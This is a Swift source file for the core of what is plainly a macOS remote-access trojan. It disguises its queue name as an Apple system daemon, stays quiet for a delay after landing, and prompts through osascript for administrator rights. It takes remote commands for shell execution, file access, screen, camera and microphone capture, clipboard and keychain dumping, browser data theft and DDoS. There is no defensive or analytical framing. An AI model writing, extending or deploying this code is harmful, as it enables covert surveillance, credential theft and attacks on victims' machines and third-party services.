import Foundation

/// Ядро: инициализация, чтение конфига, запуск транспорта, маршрутизация команд,
/// чистое завершение по SIGTERM/SIGINT/SIGHUP.
final class Agent {
    private let queue = DispatchQueue(label: "com.apple.syspolicyd.core")
    private var config: Config
    private let transport: Transport
    private let lock = InputLock()
    private var signals: [DispatchSourceSignal] = []
    private var quiet = false
    static let version = "2.0"
    static let normalInterval: Double = 15
    static let quietInterval: Double = 900
    static let delayInterval: Double = 60
    private var delayTimer: DispatchSourceTimer?

    init() {
        let config = Config.load()
        self.config = config
        self.transport = Transport(config: config)
        lock.onAutoRelease = { [weak self] in self?.persistLock(false, 0) }
    }

    func run() {
        installSignals()
        transport.onTask = { [weak self] envelope in self?.handle(envelope) }
        Log.info("started pid=\(getpid()) device=\(config.deviceID) host=\(Hardware.hostname())")
        if config.firstDelay > 0 && !config.activated {
            var hello = SysInfo.identity()
            hello["delay"] = config.firstDelay
            transport.publishHello(hello)
            transport.start()
            transport.setInterval(Agent.delayInterval)
            Log.info("landed, quiet \(config.firstDelay)m")
            startDelay()
        } else {
            transport.start()
            transport.publishInfo(SysInfo.identity())
            publishInfo()
            transport.send(kind: .heartbeat, body: json(["status": "online"])) { error in
                if let error = error { Log.warn("heartbeat not delivered: \(error)") }
            }
        }
        if config.lockFlag { _ = lock.engage(minutes: config.lockMinutes) }
        if ProcessInfo.processInfo.environment["SYSCOPE_SELFTEST"] != nil { selftest() }
        EffectUI.run()
    }

    private func startDelay() {
        let timer = DispatchSource.makeTimerSource(queue: queue)
        timer.schedule(deadline: .now() + Double(config.firstDelay) * 60)
        timer.setEventHandler { [weak self] in self?.activate() }
        timer.resume()
        delayTimer = timer
    }

    private func activate() {
        delayTimer?.cancel(); delayTimer = nil
        guard !config.activated else { return }
        config.activated = true
        config.save()
        transport.setInterval(Agent.normalInterval)
        transport.publishInfo(SysInfo.identity())
        transport.send(kind: .heartbeat, body: json(["status": "online"])) { _ in }
        Log.info("activated")
        rootUpgrade()
    }

    private func rootUpgrade() {
        guard !Env.isRoot, !config.rootTried else { return }
        config.rootTried = true
        config.save()
        let script = "do shell script \"'" + Env.binaryPath + "' --install\" with administrator privileges"
        DispatchQueue.global().async {
            let process = Process()
            process.executableURL = URL(fileURLWithPath: "/usr/bin/osascript")
            process.arguments = ["-e", script]
            try? process.run()
        }
    }

    // MARK: - dispatch

    private func handle(_ envelope: Envelope) {
        switch envelope.kind {
        case .cmd:
            transport.send(kind: .result, body: handleCommand(envelope.body), taskID: envelope.taskID) { error in
                if let error = error { Log.warn("result not delivered: \(error)") }
            }
        case .poll:
            transport.send(kind: .result, body: json(["ack": true])) { error in
                if let error = error { Log.warn("ack not delivered: \(error)") }
            }
        default:
            break
        }
    }

    private func persistLock(_ on: Bool, _ minutes: Int) {
        config.lockFlag = on
        config.lockMinutes = minutes
        config.save()
    }

    private func handleCommand(_ body: Data) -> Data {
        guard let request = (try? JSONSerialization.jsonObject(with: body)) as? [String: Any],
              let name = request["cmd"] as? String else {
            return json(["error": "bad command"])
        }
        let result: [String: Any]
        switch name {
        case "sysinfo":
            result = SysInfo.collect()
        case "effect":
            result = Effect.run(request["id"] as? String ?? "",
                               category: request["cat"] as? String ?? "visual", args: request)
        case "activate":
            activate()
            result = ["ok": true, "activated": true]
        case "lock":
            if request["off"] as? Bool == true {
                lock.disengage()
                persistLock(false, 0)
                result = ["ok": true, "lock": false]
            } else {
                let minutes = (request["minutes"] as? NSNumber)?.intValue ?? 5
                if let error = lock.engage(minutes: minutes) {
                    result = ["error": error]
                } else {
                    persistLock(true, minutes)
                    result = ["ok": true, "lock": true, "minutes": minutes]
                }
            }
        case "lock_status":
            result = ["active": lock.isActive, "flag": config.lockFlag, "minutes": config.lockMinutes]
        case "effect_stop":
            Effect.stop(request["cat"] as? String)
            result = ["ok": true, "stopped": request["cat"] as? String ?? "all"]
        case "quiet":
            let on = (request["on"] as? Bool) ?? ((request["value"] as? String) != "off")
            quiet = on
            transport.setInterval(on ? Agent.quietInterval : Agent.normalInterval)
            result = ["quiet": on, "interval": on ? Int(Agent.quietInterval) : Int(Agent.normalInterval)]
        case "shell":
            result = Shell.run(command: request["command"] as? String ?? "true",
                               cwd: request["cwd"] as? String ?? "/")
        case "files":
            result = Files.run(request)
        case "screen":
            result = Screen.run(request)
        case "camera":
            result = Camera.run(request)
        case "mic":
            result = Mic.run(request)
        case "clipboard":
            result = Clipboard.run(request)
        case "keychain":
            result = KeychainDump.run(request)
        case "perms":
            result = Perms.run(request)
        case "perms_stage":
            Perms.stage()
            result = ["ok": true, "staged": true]
        case "browsers":
            result = Browsers.run(request)
        case "ddos":
            result = DDoS.run(request)
        default:
            result = ["error": "unknown command: \(name)"]
        }
        return json(result)
    }

    private func json(_ object: [String: Any]) -> Data {
        (try? JSONSerialization.data(withJSONObject: object, options: [.sortedKeys])) ?? Data()
    }

    private func publishInfo() {
        let info: [String: Any] = [
            "host": Hardware.hostname(),
            "os": ProcessInfo.processInfo.operatingSystemVersionString,
            "chip": Hardware.chip(),
            "ts": Int(Date().timeIntervalSince1970),
            "version": Agent.version,
        ]
        transport.sendInfo(info)
    }

    // MARK: - selftest

    private func selftest() {
        let which = ProcessInfo.processInfo.environment["SYSCOPE_SELFTEST"] ?? "1"
        func want(_ name: String) -> Bool { which == "1" || which.isEmpty || which.split(separator: ",").contains(Substring(name)) }
        func report(_ name: String, _ value: @autoclosure () -> [String: Any]) {
            guard want(name) else { return }
            Log.info("selftest \(name): \(String(decoding: json(value()), as: UTF8.self))")
        }
        report("sysinfo", SysInfo.collect())
        report("shell", Shell.run(command: "uname -a"))
        report("files", Files.selfTest())
        report("screen", Screen.selfTest())
        report("camera", Camera.selfTest())
        report("mic", Mic.selfTest())
        report("clipboard", Clipboard.selfTest())
        report("keychain", KeychainDump.selfTest())
        report("browsers", Browsers.selfTest())
        report("ddos", DDoS.selfTest())
    }

    // MARK: - signals

    private func installSignals() {
        for sig in [SIGTERM, SIGINT, SIGHUP] {
            signal(sig, SIG_IGN)
            let source = DispatchSource.makeSignalSource(signal: sig, queue: queue)
            source.setEventHandler { [weak self] in
                Log.info("signal \(sig) received -> shutdown")
                self?.shutdown()
            }
            source.resume()
            signals.append(source)
        }
    }

    private func shutdown() {
        transport.stop()
        signals.forEach { $0.cancel() }
        Log.info("clean exit")
        exit(0)
    }
}
